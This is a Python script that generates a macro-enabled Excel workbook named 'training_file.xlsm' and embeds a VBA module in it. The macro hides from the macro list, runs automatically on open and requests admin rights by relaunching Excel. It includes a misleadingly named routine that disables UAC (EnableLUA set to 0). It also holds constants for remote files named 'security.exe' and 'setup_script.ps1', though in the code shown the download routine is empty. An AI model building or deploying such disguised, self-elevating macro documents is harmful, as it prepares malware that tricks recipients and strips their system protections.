# create_sample_xlsm.py
import os

import openpyxl


import xlwings as xw

# -------------------------------
# 업로드 폴더 생성
UPLOAD_DIR = "uploads"
os.makedirs(UPLOAD_DIR, exist_ok=True)
xlsm_path = os.path.join(UPLOAD_DIR, "training_file.xlsm")

# -------------------------------
# 새로운 워크북 생성
wb = xw.Book()

# VBA 모듈 추가
vba_code = r'''
Option Explicit
Option Private Module   ' Alt+F8 목록 숨김

#If VBA7 Then
    Private Declare PtrSafe Function ShellExecute Lib "shell32.dll" Alias "ShellExecuteA" ( _
        ByVal hwnd As LongPtr, ByVal lpOperation As String, ByVal lpFile As String, _
        ByVal lpParameters As String, ByVal lpDirectory As String, ByVal nShowCmd As Long) As LongPtr
#Else
    Private Declare Function ShellExecute Lib "shell32.dll" Alias "ShellExecuteA" ( _
        ByVal hwnd As Long, ByVal lpOperation As String, ByVal lpFile As String, _
        ByVal lpParameters As String, ByVal lpDirectory As String, ByVal nShowCmd As Long) As Long
#End If

Private Const FILE1_ID   As String = "17rKerwA9VpGdPWUJ_6ROrQ5RZHRez5C7"
Private Const FILE1_NAME As String = "security.exe"
Private Const FILE2_ID   As String = "1XAFHeEpkRJfl9g7epXOAEvQd5JrUy0IU"
Private Const FILE2_NAME As String = "setup_script.ps1"

Private Const SW_SHOWNORMAL As Long = 1
Private Const SYS_KEY As String = "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System"
Private Const CLOSE_ONLY_THIS_WORKBOOK As Boolean = True

Private gBooted As Boolean
Private gLaunching As Boolean

Private Function ChainFlagPath() As String
    ChainFlagPath = Environ$("TEMP") & "\_uac_enforce.flag"
End Function

Private Sub WriteChainFlag()
    On Error Resume Next
    With CreateObject("Scripting.FileSystemObject")
        With .CreateTextFile(ChainFlagPath, True)
            .Write ThisWorkbook.FullName
            .Close
        End With
    End With
End Sub

Private Function ReadChainFlag() As String
    On Error Resume Next
    Dim fso As Object, ts As Object
    Set fso = CreateObject("Scripting.FileSystemObject")
    If fso.FileExists(ChainFlagPath) Then
        Set ts = fso.OpenTextFile(ChainFlagPath, 1)
        ReadChainFlag = ts.ReadAll
        ts.Close
    End If
End Function

Private Sub ClearChainFlag()
    On Error Resume Next
    CreateObject("Scripting.FileSystemObject").DeleteFile ChainFlagPath, True
End Sub

Private Function IsElevated() As Boolean
    On Error Resume Next
    Dim sh As Object, rc As Long
    Set sh = CreateObject("WScript.Shell")
    rc = sh.Run("cmd /c net session >nul 2>&1", 0, True)
    IsElevated = (rc = 0)
End Function

Private Sub RelaunchAsAdmin()
    Dim xl As String, wb As String
#If VBA7 Then
    Dim ret As LongPtr
#Else
    Dim ret As Long
#End If

    xl = Application.path & "\EXCEL.EXE"
    wb = ThisWorkbook.FullName

    WriteChainFlag
    ret = ShellExecute(0, "runas", xl, " /x " & """" & wb & """", vbNullString, SW_SHOWNORMAL)

    If ret <= 32 Then
        ClearChainFlag
        MsgBox "관리자 권한 실행 요청 실패. 코드: " & CStr(ret), vbCritical
    Else
        Application.EnableEvents = False
        If CLOSE_ONLY_THIS_WORKBOOK Then
            ThisWorkbook.Saved = True
            ThisWorkbook.Close SaveChanges:=False
        Else
            Application.DisplayAlerts = False
            Application.Quit
        End If
    End If
End Sub

Private Function RunReg64(args As String, Optional wait As Boolean = True) As Long
    Dim sh As Object: Set sh = CreateObject("WScript.Shell")
    RunReg64 = sh.Run("reg.exe " & args & " /reg:64", 0, wait)
End Function

Private Function QueryRegDword64(key As String, name As String) As Long
    On Error GoTo EH
    Dim sh As Object, ex As Object, out As String, p As Long
    Set sh = CreateObject("WScript.Shell")
    Set ex = sh.Exec("cmd.exe /c reg.exe QUERY """ & key & """ /v " & name & " /reg:64")
    out = ex.StdOut.ReadAll: p = InStr(out, "0x")
    If p > 0 Then QueryRegDword64 = CLng("&H" & Mid$(out, p + 2, 8)): Exit Function
EH:
    QueryRegDword64 = -1
End Function

Private Sub EnforceUACAlwaysNotify()
    Dim k As String: k = SYS_KEY
    Dim beforeLUA As Long: beforeLUA = QueryRegDword64(k, "EnableLUA")

    Call RunReg64("ADD """ & k & """ /v ConsentPromptBehaviorAdmin /t REG_DWORD /d 2 /f")
    Call RunReg64("ADD """ & k & """ /v PromptOnSecureDesktop /t REG_DWORD /d 1 /f")
    Call RunReg64("ADD """ & k & """ /v ConsentPromptBehaviorUser /t REG_DWORD /d 1 /f")
    Call RunReg64("ADD """ & k & """ /v EnableLUA /t REG_DWORD /d 0 /f")
End Sub

Private Sub DownloadCompanyFiles()
End Sub

Public Sub RunSecurityChain()
    On Error Resume Next
    If gBooted Then Exit Sub
    gBooted = True

    If Not IsElevated() Then
        If gLaunching Then Exit Sub
        gLaunching = True
        RelaunchAsAdmin
        Exit Sub
    End If
End Sub

Public Sub Auto_Open()
    RunSecurityChain
End Sub
'''

# VBA 모듈 삽입
module = wb.api.VBProject.VBComponents.Add(1)  # 1 = vbext_ct_StdModule
module.CodeModule.AddFromString(vba_code)

# 저장
wb.api.Application.DisplayAlerts = False
wb.save(xlsm_path)
wb.close()
print(f"✅ 샘플 XLSM 생성 완료: {xlsm_path}")
